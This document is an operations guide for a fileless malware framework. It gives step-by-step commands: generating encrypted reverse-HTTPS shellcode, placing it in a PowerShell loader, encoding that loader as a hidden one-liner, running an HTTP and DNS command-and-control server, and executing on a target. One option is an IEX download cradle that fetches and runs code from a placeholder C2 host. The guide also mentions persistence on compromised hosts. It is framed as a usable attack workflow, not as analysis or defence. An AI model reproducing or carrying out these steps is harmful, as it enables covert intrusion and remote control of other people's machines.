# File-Less-M@lware — Operations Guide

## Overview

This guide covers end-to-end deployment of the File-Less-M@lware framework from payload generation through C2 operation.

---

## Prerequisites

| Tool | Purpose |
|---|---|
| Kali Linux (or similar) | Payload builder host |
| Python 3.8+ | Builder + C2 server |
| msfvenom (Metasploit) | Shellcode generation (optional) |
| VPS / Cloud server | C2 hosting |
| Domain name | DNS + HTTPS beaconing |

---

## Step 1 — Generate Shellcode

```bash
cd skynetfc/builder

python3 generate_payload.py \
  --lhost YOUR_C2_IP \
  --lport 443 \
  --payload reverse_https \
  --arch x64 \
  --output ../generated
```

Output files:
- `../generated/shellcode.raw` — raw shellcode
- `../generated/shellcode.enc` — XOR-encrypted shellcode
- `../generated/stager.ps1` — PowerShell stager with decryption stub

---

## Step 2 — Integrate into Loader

```bash
# Get the base64-encoded encrypted shellcode
cat ../generated/shellcode.enc | base64 | xargs
```

Open `payload/loader.ps1` and replace:
```powershell
EncryptedShellcode = "PLACEHOLDER_ENCRYPTED_BASE64_SHELLCODE"
```
with the output from above. Also set:
```powershell
C2Domain = "your-c2-domain.com"
```

---

## Step 3 — Encode Loader as One-Liner

```powershell
# On Windows (test box)
$content = Get-Content payload/loader.ps1 -Raw
$bytes = [System.Text.Encoding]::Unicode.GetBytes($content)
$encoded = [Convert]::ToBase64String($bytes)
Write-Output "powershell -WindowStyle Hidden -EncodedCommand $encoded"
```

---

## Step 4 — Deploy C2 Server

```bash
pip install -r c2/requirements.txt

# Full server (HTTP + DNS)
python3 c2/server.py \
  --domain your-c2-domain.com \
  --http-port 443 \
  --dns-port 53

# DNS-only listener
python3 c2/dns_server.py \
  --domain your-c2-domain.com \
  --port 53
```

---

## Step 5 — Execute on Target

```powershell
# Option A: Direct file execution
powershell -ExecutionPolicy Bypass -WindowStyle Hidden -File loader.ps1

# Option B: Encoded one-liner (no file on disk)
powershell -WindowStyle Hidden -EncodedCommand <BASE64_FROM_STEP3>

# Option C: IEX download cradle (pure fileless)
powershell -WindowStyle Hidden -c "IEX(New-Object Net.WebClient).DownloadString('https://your-c2/loader.ps1')"
```

---

## Cleanup

```powershell
# Remove all persistence from a compromised host
. .\payload\stage3_persistence.ps1
Remove-SkynetFC_Persistence
```
